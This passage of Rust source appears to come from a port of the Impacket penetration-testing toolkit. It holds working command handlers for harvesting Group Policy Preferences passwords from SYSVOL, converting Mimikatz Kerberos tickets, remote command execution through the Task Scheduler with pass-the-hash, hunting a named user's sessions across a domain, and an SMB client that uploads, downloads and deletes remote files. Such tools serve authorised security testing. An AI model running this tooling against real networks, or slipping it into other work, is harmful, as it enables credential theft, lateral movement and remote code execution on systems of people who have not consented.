            for rel_xml in &gpp_relative_paths {
                let full_xml_path = format!("{}\\{}", gpo_path, rel_xml);
                if let Ok(xml_bytes) = conn.read_full_file(&full_xml_path) {
                    let xml_str = if xml_bytes.starts_with(&[0xff, 0xfe]) {
                        impacket_core::decode_utf16le(&xml_bytes[2..])
                            .unwrap_or_else(|_| String::from_utf8_lossy(&xml_bytes).into_owned())
                    } else if xml_bytes.starts_with(&[0xef, 0xbb, 0xbf]) {
                        String::from_utf8_lossy(&xml_bytes[3..]).into_owned()
                    } else {
                        String::from_utf8_lossy(&xml_bytes).into_owned()
                    };

                    if let Ok(creds) = impacket_sam::parse_gpp_xml(&xml_str, &full_xml_path) {
                        for c in creds {
                            total_creds += 1;
                            println!("[+] Found GPP credential in: {}", c.file_path);
                            println!("    User       : {}", c.user_name);
                            if let Some(ref n) = c.new_name {
                                println!("    New Name   : {}", n);
                            }
                            println!("    Password   : {}", c.password);
                            if let Some(ref ch) = c.changed {
                                println!("    Changed    : {}", ch);
                            }
                            if let Some(ref desc) = c.description {
                                println!("    Description: {}", desc);
                            }
                        }
                    }
                }
            }
        }
    }

    if total_creds == 0 {
        println!("[*] SYSVOL scan complete. No Group Policy Preferences passwords found.");
    } else {
        println!("[+] SYSVOL scan complete. Total passwords found: {}", total_creds);
    }
}

fn cmd_ticket_converter(args: &[String]) {
    use impacket_core::decode_base64;
    use impacket_krb5::ccache::CCache;

    print!("{}", version::BANNER);
    let is_base64 = args.iter().any(|a| a == "-b" || a == "--base64");
    let pos_args: Vec<&str> = args
        .iter()
        .map(String::as_str)
        .filter(|&a| a != "-b" && a != "--base64")
        .collect();

    if pos_args.len() < 2 {
        eprintln!("[-] usage: ticketConverter <INPUT_FILE> <OUTPUT_FILE> [-b|--base64]");
        eprintln!("    Converts between Windows Mimikatz (.kirbi) and MIT Kerberos (.ccache)");
        std::process::exit(1);
    }

    let input_path = pos_args[0];
    let output_path = pos_args[1];

    let raw_bytes = if is_base64 {
        let text = match std::fs::read_to_string(input_path) {
            Ok(t) => t,
            Err(e) => {
                eprintln!("[-] cannot read input file '{}': {}", input_path, e);
                std::process::exit(1);
            }
        };
        match decode_base64(&text) {
            Ok(b) => b,
            Err(e) => {
                eprintln!("[-] base64 decode error: {}", e);
                std::process::exit(1);
            }
        }
    } else {
        match std::fs::read(input_path) {
            Ok(b) => b,
            Err(e) => {
                eprintln!("[-] cannot read input file '{}': {}", input_path, e);
                std::process::exit(1);
            }
        }
    };

    if raw_bytes.is_empty() {
        eprintln!("[-] input file is empty");
        std::process::exit(1);
    }

    match raw_bytes[0] {
        0x76 => {
            println!("[*] Detected input format: Windows Mimikatz .kirbi (KRB-CRED)");
            match CCache::from_kirbi(&raw_bytes) {
                Ok(ccache) => {
                    let out_data = ccache.to_bytes();
                    if let Err(e) = std::fs::write(output_path, &out_data) {
                        eprintln!("[-] cannot write output file '{}': {}", output_path, e);
                        std::process::exit(1);
                    }
                    println!(
                        "[+] Converted to MIT .ccache v4 ({} credentials, written to '{}')",
                        ccache.credentials.len(),
                        output_path
                    );
                }
                Err(e) => {
                    eprintln!("[-] kirbi parse error: {}", e);
                    std::process::exit(1);
                }
            }
        }
        0x05 => {
            println!("[*] Detected input format: MIT Kerberos .ccache");
            match CCache::parse(&raw_bytes) {
                Ok(ccache) => match ccache.to_kirbi() {
                    Ok(kirbi_data) => {
                        if let Err(e) = std::fs::write(output_path, &kirbi_data) {
                            eprintln!("[-] cannot write output file '{}': {}", output_path, e);
                            std::process::exit(1);
                        }
                        println!(
                            "[+] Converted to Windows Mimikatz .kirbi ({} credentials, written to '{}')",
                            ccache.credentials.len(),
                            output_path
                        );
                    }
                    Err(e) => {
                        eprintln!("[-] kirbi encode error: {}", e);
                        std::process::exit(1);
                    }
                },
                Err(e) => {
                    eprintln!("[-] ccache parse error: {}", e);
                    std::process::exit(1);
                }
            }
        }
        other => {
            eprintln!(
                "[-] Unknown Kerberos ticket format: magic byte 0x{:02X} (expected 0x76 for .kirbi or 0x05 for .ccache)",
                other
            );
            std::process::exit(1);
        }
    }
}

fn cmd_atexec(args: &[String]) {
    print!("{}", version::BANNER);
    if args.iter().any(|a| a == "--opsec" || a == "-opsec") {
        print_opsec_profile("atexec");
    }
    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };
    let command = match positional_after_target(args) {
        Some(c) => c,
        None => {
            eprintln!("[-] atexec needs a command: atexec <TARGET> \"<command>\" [-hashes :NT]");
            std::process::exit(1);
        }
    };
    let cred = match credential_from(&spec) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };
    match impacket_msrpc::exec::atexec(
        spec.effective_target_ip(),
        &spec.domain,
        &spec.username,
        &cred,
        &command,
        spec.compat_profile,
        DEFAULT_TIMEOUT,
    ) {
        Ok(output) => {
            print!("{}", output);
            if !output.ends_with('\n') {
                println!();
            }
        }
        Err(e) => {
            eprintln!("[-] atexec error: {}", e);
            std::process::exit(1);
        }
    }
}

fn cmd_atq(args: &[String]) {
    print!("{}", version::BANNER);
    if args.is_empty() {
        println!("Usage: atq <TARGET> [-hashes LM:NT] [options]");
        println!();
        println!("Options:");
        println!("  -path <FOLDER>     Folder path to query (default: '\\')");
        println!("  -recursive         Recursively enumerate all tasks across all subfolders");
        println!("  -info <TASK_PATH>  Query task enabled status, operational state, and XML definition");
        println!("  -xml <TASK_PATH>   Retrieve raw task XML configuration definition");
        println!("  -hashes LM:NT      NTLM pass-the-hash authentication");
        return;
    }
    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };

    let mut task_target: Option<String> = None;
    let mut xml_only = false;
    let mut query_path = "\\".to_string();
    let mut recursive = false;
    let mut i = 0;
    while i < args.len() {
        if (args[i] == "-info" || args[i] == "-task") && i + 1 < args.len() {
            task_target = Some(args[i + 1].clone());
            i += 2;
            continue;
        }
        if args[i] == "-xml" && i + 1 < args.len() {
            task_target = Some(args[i + 1].clone());
            xml_only = true;
            i += 2;
            continue;
        }
        if args[i] == "-path" && i + 1 < args.len() {
            query_path = args[i + 1].clone();
            i += 2;
            continue;
        }
        if args[i] == "-recursive" || args[i] == "-all" || args[i] == "-r" {
            recursive = true;
        }
        i += 1;
    }

    println!("[*] Connecting to Task Scheduler Service (MS-TSCH) on {}...", spec.effective_target_ip());
    match open_pipe_transport(&spec, "atsvc", IFACE_TSCH) {
        Ok(transport) => {
            let mut client = TschClient::new(transport);
            if let Some(ref task) = task_target {
                if xml_only {
                    println!("[*] Retrieving XML for task '{}'...", task);
                    match client.retrieve_task(task) {
                        Ok(xml) => println!("{}", xml),
                        Err(e) => eprintln!("[-] SchRpcRetrieveTask error: {}", e),
                    }
                } else {
                    println!("[*] Inspecting task '{}'...", task);
                    match client.get_task_info(task) {
                        Ok(info) => {
                            println!("[+] Task Information:");
                            println!("    Enabled : {}", info.enabled);
                            println!("    State   : {}", info.state.name());
                        }
                        Err(e) => eprintln!("[-] SchRpcGetTaskInfo error: {}", e),
                    }
                    match client.retrieve_task(task) {
                        Ok(xml) => {
                            println!("[+] Task Definition XML:");
                            println!("{}", xml);
                        }
                        Err(e) => eprintln!("[-] SchRpcRetrieveTask error: {}", e),
                    }
                }
            } else if recursive {
                println!("[*] Recursively enumerating tasks under '{}'...", query_path);
                match client.enum_all_tasks_recursive(&query_path) {
                    Ok(tasks) => {
                        println!("[+] Found {} tasks:", tasks.len());
                        for t in &tasks {
                            println!("  {}", t);
                        }
                    }
                    Err(e) => eprintln!("[-] Error enumerating tasks: {}", e),
                }
            } else {
                println!("[*] Enumerating tasks and folders in '{}'...", query_path);
                match client.enum_tasks(&query_path) {
                    Ok(tasks) => {
                        println!("[+] Tasks in '{}' ({}):", query_path, tasks.len());
                        for t in &tasks {
                            println!("  [Task]   {}", t);
                        }
                    }
                    Err(e) => eprintln!("[-] Error enumerating tasks: {}", e),
                }
                match client.enum_folders(&query_path) {
                    Ok(folders) => {
                        println!("[+] Folders in '{}' ({}):", query_path, folders.len());
                        for f in &folders {
                            println!("  [Folder] {}", f);
                        }
                    }
                    Err(e) => eprintln!("[-] Error enumerating folders: {}", e),
                }
            }
        }
        Err(e) => eprintln!("[-] Failed opening \\PIPE\\atsvc: {}", e),
    }
}

fn cmd_eventlog(args: &[String]) {
    print!("{}", version::BANNER);
    if args.is_empty() {
        println!("Usage: eventlog <TARGET> [-hashes LM:NT] [options]");
        println!();
        println!("Windows Event Log remote reader over MS-EVEN6 (\\PIPE\\eventlog)");
        println!();
        println!("Options:");
        println!("  -channel, -c <NAME>   Channel name (e.g. 'Security', 'System', 'Application'). Default: System");
        println!("  -xpath, -q <QUERY>    XPath query filter (e.g. '*[System[(EventID=4624)]]'). Default: '*'");
        println!("  -max, -n <COUNT>      Maximum events to retrieve (default: 20)");
        println!("  -reverse, -r          Read newest events first (default: true)");
        println!("  -forward              Read oldest events first");
        println!("  -xml                  Display full reconstructed XML instead of single-line summary");
        println!("  -pipe <PIPE>          Named pipe (default: \\PIPE\\eventlog)");
        println!("  -hashes LM:NT         NTLM pass-the-hash authentication");
        return;
    }

    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };

    let mut channel = "System".to_string();
    let mut xpath_query = "*".to_string();
    let mut max_count: u32 = 20;
    let mut reverse = true;
    let mut show_xml = false;
    let mut pipe_name = r"\PIPE\eventlog".to_string();

    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "-channel" | "-c" if i + 1 < args.len() => {
                channel = args[i + 1].clone();
                i += 2;
            }
            "-xpath" | "-q" if i + 1 < args.len() => {
                xpath_query = args[i + 1].clone();
                i += 2;
            }
            "-max" | "-n" if i + 1 < args.len() => {
                max_count = args[i + 1].parse().unwrap_or(20);
                i += 2;
            }
            "-reverse" | "-r" => {
                reverse = true;
                i += 1;
            }
            "-forward" => {
                reverse = false;
                i += 1;
            }
            "-xml" => {
                show_xml = true;
                i += 1;
            }
            "-pipe" if i + 1 < args.len() => {
                pipe_name = args[i + 1].clone();
                i += 2;
            }
            _ => i += 1,
        }
    }

    println!("[*] Connecting to {} over {}...", spec.effective_target_ip(), pipe_name);
    match open_pipe_transport(&spec, &pipe_name, IFACE_EVEN6) {
        Ok(transport) => {
            let mut client = impacket_msrpc::even6::Even6Client::new(transport);
            let dir_str = if reverse { "reverse (newest first)" } else { "forward (oldest first)" };
            println!(
                "[*] Querying channel '{}' with query '{}' (max: {}, {})...",
                channel, xpath_query, max_count, dir_str
            );

            match client.fetch_events(&channel, &xpath_query, max_count, reverse) {
                Ok(events) => {
                    if events.is_empty() {
                        println!("[*] No events returned matching query.");
                    } else {
                        println!("[+] Retrieved {} event(s):", events.len());
                        println!();
                        for (idx, evt) in events.iter().enumerate() {
                            if show_xml {
                                println!("--- Event #{} ---", idx + 1);
                                println!("{}", evt.to_xml_string());
                                println!();
                            } else {
                                println!("  [{}] {}", idx + 1, evt.to_summary_string());
                                if !evt.data_strings.is_empty() {
                                    println!("      Data: {}", evt.data_strings.join(", "));
                                }
                            }
                        }
                    }
                }
                Err(e) => {
                    eprintln!("[-] Failed to query event log: {}", e);
                    std::process::exit(1);
                }
            }
        }
        Err(e) => {
            eprintln!("[-] Failed opening {}: {}", pipe_name, e);
            std::process::exit(1);
        }
    }
}

fn netview_single_target(
    spec: &TargetSpec,
    do_shares: bool,
    do_sessions: bool,
    do_files: bool,
    do_users: bool,
    do_info: bool,
    check_user: Option<&str>,
) {
    let server_name = format!(r"\\{}", spec.effective_target_ip());

    if do_shares || do_sessions || do_files {
        println!("[*] Connecting to Server Service (MS-SRVS) on {}...", spec.effective_target_ip());
        match open_pipe_transport(spec, "srvsvc", IFACE_SRVS) {
            Ok(transport) => {
                let mut client = SrvsClient::new(transport);
                if do_shares {
                    match client.net_share_enum(&server_name) {
                        Ok(shares) => {
                            println!("[*] Enumerated {} shares on {}:", shares.len(), spec.effective_target_ip());
                            for s in &shares {
                                println!("  {:<18} {:<16} {}", s.netname, s.share_type.name(), s.remark);
                            }
                        }
                        Err(e) => eprintln!("[-] NetrShareEnum error: {}", e),
                    }
                }
                if do_sessions {
                    match client.net_session_enum(&server_name) {
                        Ok(sessions) => {
                            println!("[*] Enumerated {} active sessions on {}:", sessions.len(), spec.effective_target_ip());
                            for s in &sessions {
                                if let Some(target_u) = check_user {
                                    if s.username.eq_ignore_ascii_case(target_u) {
                                        println!(
                                            "[!!!] TARGET USER DETECTED: '{}' active on {} (client: {})",
                                            s.username, spec.effective_target_ip(), s.client_name
                                        );
                                    }
                                }
                                println!(
                                    "  {:<20} User: {:<16} Active: {}s Idle: {}s",
                                    s.client_name, s.username, s.active_time_secs, s.idle_time_secs
                                );
                            }
                        }
                        Err(e) => eprintln!("[-] NetrSessionEnum error: {}", e),
                    }
                }
                if do_files {
                    match client.net_file_enum(&server_name) {
                        Ok(files) => {
                            println!("[*] Enumerated {} open files on {}:", files.len(), spec.effective_target_ip());
                            for f in &files {
                                if let Some(target_u) = check_user {
                                    if f.user_name.eq_ignore_ascii_case(target_u) {
                                        println!(
                                            "[!!!] TARGET USER FILE LOCK: '{}' open file on {} ('{}')",
                                            f.user_name, spec.effective_target_ip(), f.path_name
                                        );
                                    }
                                }
                                println!(
                                    "  ID: {:<6} Perms: {:<12} Locks: {:<4} User: {:<16} Path: {}",
                                    f.id, f.permissions_string(), f.num_locks, f.user_name, f.path_name
                                );
                            }
                        }
                        Err(e) => eprintln!("[-] NetrFileEnum error: {}", e),
                    }
                }
            }
            Err(e) => eprintln!("[-] Failed opening \\PIPE\\srvsvc: {}", e),
        }
    }

    if do_info || do_users {
        println!("[*] Connecting to Workstation Service (MS-WKST) on {}...", spec.effective_target_ip());
        match open_pipe_transport(spec, "wkssvc", IFACE_WKST) {
            Ok(transport) => {
                let mut client = WkstClient::new(transport);
                if do_info {
                    match client.get_info(&server_name) {
                        Ok(info) => {
                            println!("[+] Workstation Information:");
                            println!("    Computer Name : {}", info.computer_name);
                            println!("    LAN Group     : {}", info.langroup);
                            println!("    Platform ID   : {}", info.platform_id);
                            println!("    Version       : {}.{}", info.ver_major, info.ver_minor);
                        }
                        Err(e) => eprintln!("[-] NetrWkstaGetInfo error: {}", e),
                    }
                    match client.get_join_information(&server_name) {
                        Ok((join_name, join_status)) => {
                            println!("[+] Join Information:");
                            println!("    Join Name     : {}", join_name);
                            println!("    Join Status   : {}", join_status.name());
                        }
                        Err(e) => eprintln!("[-] NetrGetJoinInformation error: {}", e),
                    }
                }
                if do_users {
                    match client.enumerate_users(&server_name) {
                        Ok(users) => {
                            println!("[*] Enumerated {} logged-on users on {}:", users.len(), spec.effective_target_ip());
                            for u in &users {
                                if let Some(target_u) = check_user {
                                    if u.username.eq_ignore_ascii_case(target_u) {
                                        println!(
                                            "[!!!] TARGET USER LOGGED ON: '{}' on {} (Domain: {})",
                                            u.username, spec.effective_target_ip(), u.logon_domain
                                        );
                                    }
                                }
                                println!("  {:<20} Domain: {:<16} Server: {}", u.username, u.logon_domain, u.logon_server);
                            }
                        }
                        Err(e) => eprintln!("[-] NetrWkstaUserEnum error: {}", e),
                    }
                }
            }
            Err(e) => eprintln!("[-] Failed opening \\PIPE\\wkssvc: {}", e),
        }
    }
}

fn cmd_netview(args: &[String]) {
    print!("{}", version::BANNER);
    if args.is_empty() || args.iter().any(|a| a == "-h" || a == "--help") {
        println!("Usage: netview <TARGET> [options]");
        println!("       netview -targets <FILE> [options]");
        println!("       netview <DC_TARGET> -domain [options]");
        println!();
        println!("Options:");
        println!("  -shares            Enumerate SMB file shares over MS-SRVS (\\PIPE\\srvsvc)");
        println!("  -sessions          Enumerate active network sessions over MS-SRVS (\\PIPE\\srvsvc)");
        println!("  -files             Enumerate opened files and locks over MS-SRVS (\\PIPE\\srvsvc)");
        println!("  -users             Enumerate currently logged-on users over MS-WKST (\\PIPE\\wkssvc)");
        println!("  -info              Query workstation OS & domain join info over MS-WKST (\\PIPE\\wkssvc)");
        println!("  -check-user <U>    Highlight when target user <U> is found in sessions or logged on");
        println!("  -targets <FILE>    Crawl multiple target hosts from a text file");
        println!("  -domain            Crawl all domain computers discovered via LDAP on target DC");
        println!("  -hashes LM:NT      NTLM pass-the-hash authentication");
        return;
    }

    let mut targets_file: Option<String> = None;
    let mut check_user: Option<String> = None;
    let mut crawl_domain = false;
    let mut rest_args = Vec::new();

    let mut i = 0;
    while i < args.len() {
        if args[i] == "-targets" && i + 1 < args.len() {
            targets_file = Some(args[i + 1].clone());
            i += 2;
        } else if args[i] == "-check-user" && i + 1 < args.len() {
            check_user = Some(args[i + 1].clone());
            i += 2;
        } else if args[i] == "-domain" {
            crawl_domain = true;
            i += 1;
        } else {
            rest_args.push(args[i].clone());
            i += 1;
        }
    }

    let do_users = args.iter().any(|a| a == "-users" || a == "-user");
    let do_info = args.iter().any(|a| a == "-info");
    let do_sessions = args.iter().any(|a| a == "-sessions" || a == "-session");
    let do_files = args.iter().any(|a| a == "-files" || a == "-file");
    let do_shares = (!do_users && !do_info && !do_sessions && !do_files) || args.iter().any(|a| a == "-shares");

    if let Some(tfile) = targets_file {
        println!("[*] Reading target hosts from file '{}'...", tfile);
        let content = match std::fs::read_to_string(&tfile) {
            Ok(c) => c,
            Err(e) => {
                eprintln!("[-] Failed reading targets file: {}", e);
                std::process::exit(1);
            }
        };

        let base_spec = parse_target_with_hashes(&rest_args).unwrap_or_else(|_| TargetSpec {
            domain: String::new(),
            username: String::new(),
            password: None,
            remote_name: String::new(),
            target_port: None,
            dc_ip: None,
            target_ip: None,
            use_kerberos: false,
            no_pass: false,
            hashes: None,
            aes_key: None,
            compat_profile: AdCompatProfile::UniversalAuto,
            proxy: None,
        });

        for line in content.lines() {
            let host = line.trim();
            if host.is_empty() || host.starts_with('#') {
                continue;
            }
            println!("\n=== Target: {} ===", host);
            let mut spec = base_spec.clone();
            spec.remote_name = host.to_string();
            spec.target_ip = None;
            netview_single_target(&spec, do_shares, do_sessions, do_files, do_users, do_info, check_user.as_deref());
        }
        return;
    }

    let spec = match parse_target_with_hashes(&rest_args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };

    if crawl_domain {
        println!("[*] Discovering domain computers via LDAP on {}...", spec.effective_target_ip());
        let addr = format!("{}:389", spec.effective_target_ip());
        let mut ldap = match LdapClient::connect(&addr, DEFAULT_TIMEOUT) {
            Ok(c) => c,
            Err(e) => {
                eprintln!("[-] LDAP connection failed: {}", e);
                std::process::exit(1);
            }
        };

        let bind_dn = if spec.username.is_empty() {
            String::new()
        } else if spec.username.contains('@') {
            spec.username.clone()
        } else if !spec.domain.is_empty() {
            format!("{}@{}", spec.username, spec.domain)
        } else {
            spec.username.clone()
        };
        let pass = spec.password.as_ref().map(|p| p.expose_secret()).unwrap_or("");
        if !bind_dn.is_empty() {
            let _ = ldap.bind_simple(&bind_dn, pass);
        }

        let base_dn = if !spec.domain.is_empty() {
            spec.domain.split('.').map(|p| format!("DC={}", p)).collect::<Vec<_>>().join(",")
        } else {
            String::new()
        };

        let filter = "(&(objectCategory=computer)(operatingSystem=*))";
        let computers = ldap.search(&base_dn, SearchScope::WholeSubtree, filter.as_bytes(), &["dNSHostName", "name"]).unwrap_or_default();
        println!("[+] Found {} domain computers to crawl.", computers.len());

        for c in computers {
            let target_host = c.get_first_raw("dNSHostName")
                .or_else(|| c.get_first_raw("name"))
                .map(|b| String::from_utf8_lossy(b).into_owned());
            if let Some(host) = target_host {
                println!("\n=== Domain Host: {} ===", host);
                let mut host_spec = spec.clone();
                host_spec.remote_name = host;
                host_spec.target_ip = None;
                netview_single_target(&host_spec, do_shares, do_sessions, do_files, do_users, do_info, check_user.as_deref());
            }
        }
        return;
    }

    netview_single_target(&spec, do_shares, do_sessions, do_files, do_users, do_info, check_user.as_deref());
}

fn smb_download_recursive(
    conn: &mut impacket_smb::SmbConnection,
    remote_path: &str,
    local_path: &std::path::Path,
) -> Result<usize, impacket_core::CoreError> {
    std::fs::create_dir_all(local_path).map_err(|e| {
        impacket_core::CoreError::ProtocolError(format!(
            "Failed creating local directory '{}': {}",
            local_path.display(),
            e
        ))
    })?;

    let entries = conn.list_directory(remote_path)?;
    let mut count = 0;
    for entry in entries {
        if entry.name == "." || entry.name == ".." {
            continue;
        }
        let child_remote = if remote_path.is_empty() {
            entry.name.clone()
        } else {
            format!(r"{}\{}", remote_path.trim_end_matches('\\'), entry.name)
        };
        let child_local = local_path.join(&entry.name);
        if entry.is_directory {
            count += smb_download_recursive(conn, &child_remote, &child_local)?;
        } else {
            match conn.read_full_file(&child_remote) {
                Ok(data) => {
                    if let Err(e) = std::fs::write(&child_local, &data) {
                        eprintln!("[-] failed writing '{}': {}", child_local.display(), e);
                    } else {
                        println!(
                            "[+] Downloaded {} ({} bytes) -> {}",
                            child_remote,
                            data.len(),
                            child_local.display()
                        );
                        count += 1;
                    }
                }
                Err(e) => eprintln!("[-] failed reading remote file '{}': {}", child_remote, e),
            }
        }
    }
    Ok(count)
}

fn smb_upload_recursive(
    conn: &mut impacket_smb::SmbConnection,
    local_path: &std::path::Path,
    remote_path: &str,
) -> Result<usize, impacket_core::CoreError> {
    if !remote_path.is_empty() {
        let _ = conn.create_directory(remote_path);
    }
    let read_dir = std::fs::read_dir(local_path).map_err(|e| {
        impacket_core::CoreError::ProtocolError(format!(
            "Failed reading local directory '{}': {}",
            local_path.display(),
            e
        ))
    })?;

    let mut count = 0;
    for res in read_dir {
        let entry = match res {
            Ok(e) => e,
            Err(_) => continue,
        };
        let file_type = match entry.file_type() {
            Ok(t) => t,
            Err(_) => continue,
        };
        let file_name = entry.file_name().to_string_lossy().to_string();
        let child_remote = if remote_path.is_empty() {
            file_name.clone()
        } else {
            format!(r"{}\{}", remote_path.trim_end_matches('\\'), file_name)
        };
        if file_type.is_dir() {
            count += smb_upload_recursive(conn, &entry.path(), &child_remote)?;
        } else {
            match std::fs::read(entry.path()) {
                Ok(data) => {
                    if let Err(e) = conn.write_full_file(&child_remote, &data) {
                        eprintln!("[-] failed uploading to '{}': {}", child_remote, e);
                    } else {
                        println!(
                            "[+] Uploaded {} ({} bytes) -> {}",
                            entry.path().display(),
                            data.len(),
                            child_remote
                        );
                        count += 1;
                    }
                }
                Err(e) => eprintln!(
                    "[-] failed reading local file '{}': {}",
                    entry.path().display(),
                    e
                ),
            }
        }
    }
    Ok(count)
}

fn cmd_smbclient(args: &[String]) {
    use std::io::{self, Write};
    print!("{}", version::BANNER);
    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };
    let cred = match credential_from(&spec) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };
    let host = spec.effective_target_ip();
    let positionals = positionals_after_target(args);

    let mut conn = match impacket_smb::SmbConnection::connect(host, 445, spec.compat_profile, DEFAULT_TIMEOUT) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] SMB connect error: {}", e);
            std::process::exit(1);
        }
    };

    if let Err(e) = conn.login(&spec.domain, &spec.username, &cred, "impacket-rs") {
        eprintln!("[-] SMB authentication error: {}", e);
        std::process::exit(1);
    }

    let dialect_name = SmbDialect::from_u16(conn.negotiated_dialect())
        .map(|d| d.name())
        .unwrap_or("Unknown");
    println!(
        "[+] Authenticated as {}\\{} via {} (signed: {})",
        spec.domain, spec.username, dialect_name, conn.signing_required()
    );

    let mut batch_commands: Vec<String> = Vec::new();
    let mut b_idx = 0;
    while b_idx < args.len() {
        if args[b_idx] == "-batch" && b_idx + 1 < args.len() {
            if let Ok(content) = std::fs::read_to_string(&args[b_idx + 1]) {
                for line in content.lines() {
                    let t = line.trim();
                    if !t.is_empty() && !t.starts_with('#') {
                        batch_commands.push(t.to_string());
                    }
                }
            } else {
                eprintln!("[-] Cannot open batch file '{}'", args[b_idx + 1]);
                std::process::exit(1);
            }
            b_idx += 2;
        } else if args[b_idx] == "-c" && b_idx + 1 < args.len() {
            for cmd in args[b_idx + 1].split(';') {
                let t = cmd.trim();
                if !t.is_empty() {
                    batch_commands.push(t.to_string());
                }
            }
            b_idx += 2;
        } else {
            b_idx += 1;
        }
    }

    if positionals.is_empty() || positionals[0] == "interactive" || !batch_commands.is_empty() {
        if batch_commands.is_empty() {
            println!("[*] Type 'help' for commands, 'exit' to quit.");
        } else {
            println!("[*] Executing {} batch command(s)...", batch_commands.len());
        }
        let mut current_share: Option<String> = None;
        let stdin = io::stdin();
        let is_batch = !batch_commands.is_empty();
        let mut batch_i = 0;
        loop {
            let prompt = match &current_share {
                Some(s) => format!("smb: \\\\{}\\{}> ", host, s),
                None => format!("smb: \\\\{}> ", host),
            };
            let cmd_str = if is_batch {
                if batch_i >= batch_commands.len() {
                    break;
                }
                let c = batch_commands[batch_i].clone();
                println!("{}{}", prompt, c);
                batch_i += 1;
                c
            } else {
                print!("{}", prompt);
                let _ = io::stdout().flush();
                let mut line = String::new();
                if stdin.read_line(&mut line).unwrap_or(0) == 0 {
                    break;
                }
                line.trim().to_string()
            };
            if cmd_str.is_empty() {
                continue;
            }
            let parts: Vec<&str> = cmd_str.split_whitespace().collect();
            match parts[0] {
                "exit" | "quit" | "q" => break,
                "help" | "?" => {
                    println!("Commands:");
                    println!("  shares                                   List remote shares");
                    println!("  use <share>                              Connect to a share");
                    println!("  ls [path]                                List directory contents");
                    println!("  get <remote_file> [local_file]           Download file");
                    println!("  mget <remote_dir> [local_dir]            Download directory recursively");
                    println!("  put <local_file> [remote_file]           Upload file");
                    println!("  mput <local_dir> [remote_dir]            Upload directory recursively");
                    println!("  mkdir <remote_dir>                       Create remote directory");
                    println!("  rmdir <remote_dir>                       Delete remote directory");
                    println!("  cat <remote_file>                        Print file contents");
                    println!("  rm <remote_file>                         Delete remote file");
                    println!("  encrypt [on|off]                         Toggle SMB3 encryption");
                    println!("  info                                     Session info");
                    println!("  exit                                     Disconnect");
                }
                "shares" => match open_pipe_transport(&spec, "srvsvc", IFACE_SRVS) {
                    Ok(transport) => {
                        let mut client = SrvsClient::new(transport);
                        let server_name = format!(r"\\{}", host);
                        match client.net_share_enum(&server_name) {
                            Ok(shares) => {
                                println!("{:<18} {:<16} Remark", "Share", "Type");
                                println!("{:-<18} {:-<16} {:-<20}", "", "", "");
                                for s in &shares {
                                    println!("{:<18} {:<16} {}", s.netname, s.share_type.name(), s.remark);
                                }
                            }
                            Err(e) => eprintln!("[-] failed listing shares: {}", e),
                        }
                    }
                    Err(e) => eprintln!("[-] srvsvc transport error: {}", e),
                },
                "use" => {
                    if parts.len() < 2 {
                        eprintln!("[-] usage: use <share>");
                        continue;
                    }
                    let share = parts[1].trim_start_matches('\\');
                    match conn.tree_connect_share(host, share) {
                        Ok(_) => {
                            println!("[+] Connected to share '{}'", share);
                            current_share = Some(share.to_string());
                        }
                        Err(e) => eprintln!("[-] failed connecting to share '{}': {}", share, e),
                    }
                }
                "ls" | "dir" => {
                    if current_share.is_none() {
                        eprintln!("[-] Select a share first with 'use <share>'");
                        continue;
                    }
                    let path = parts.get(1).copied().unwrap_or("");
                    match conn.list_directory(path) {
                        Ok(entries) => display_directory_listing(&entries),
                        Err(e) => eprintln!("[-] list directory error: {}", e),
                    }
                }
                "get" => {
                    if current_share.is_none() {
                        eprintln!("[-] Select a share first with 'use <share>'");
                        continue;
                    }
                    if parts.len() < 2 {
                        eprintln!("[-] usage: get <remote_file> [local_file]");
                        continue;
                    }
                    let remote_path = parts[1];
                    let local_path = parts.get(2).copied().unwrap_or_else(|| {
                        remote_path.rsplit(&['/', '\\'][..]).next().unwrap_or(remote_path)
                    });
                    match conn.read_full_file(remote_path) {
                        Ok(data) => match std::fs::write(local_path, &data) {
                            Ok(_) => println!("[+] Downloaded {} ({} bytes) -> {}", remote_path, data.len(), local_path),
                            Err(e) => eprintln!("[-] failed writing local file '{}': {}", local_path, e),
                        },
                        Err(e) => eprintln!("[-] read error: {}", e),
                    }
                }
                "put" => {
                    if current_share.is_none() {
                        eprintln!("[-] Select a share first with 'use <share>'");
                        continue;
                    }
                    if parts.len() < 2 {
                        eprintln!("[-] usage: put <local_file> [remote_file]");
                        continue;
                    }
                    let local_path = parts[1];
                    let remote_path = parts.get(2).copied().unwrap_or_else(|| {
                        local_path.rsplit(&['/', '\\'][..]).next().unwrap_or(local_path)
                    });
                    match std::fs::read(local_path) {
                        Ok(data) => match conn.write_full_file(remote_path, &data) {
                            Ok(_) => println!("[+] Uploaded {} ({} bytes) -> {}", local_path, data.len(), remote_path),
                            Err(e) => eprintln!("[-] write error: {}", e),
                        },
                        Err(e) => eprintln!("[-] failed reading local file '{}': {}", local_path, e),
                    }
                }
                "cat" => {
                    if current_share.is_none() {
                        eprintln!("[-] Select a share first with 'use <share>'");
                        continue;
                    }
                    if parts.len() < 2 {
                        eprintln!("[-] usage: cat <remote_file>");
                        continue;
                    }
                    match conn.read_full_file(parts[1]) {
                        Ok(data) => {
                            let _ = io::stdout().write_all(&data);
                            if !data.ends_with(b"\n") {
                                println!();
                            }
                        }
                        Err(e) => eprintln!("[-] cat error: {}", e),
                    }
                }
                "rm" | "del" => {
                    if current_share.is_none() {
                        eprintln!("[-] Select a share first with 'use <share>'");
                        continue;
                    }
                    if parts.len() < 2 {
                        eprintln!("[-] usage: rm <remote_file>");
                        continue;
                    }
                    match conn.delete_file(parts[1]) {
                        Ok(_) => println!("[+] Deleted '{}'", parts[1]),
                        Err(e) => eprintln!("[-] delete error: {}", e),
                    }
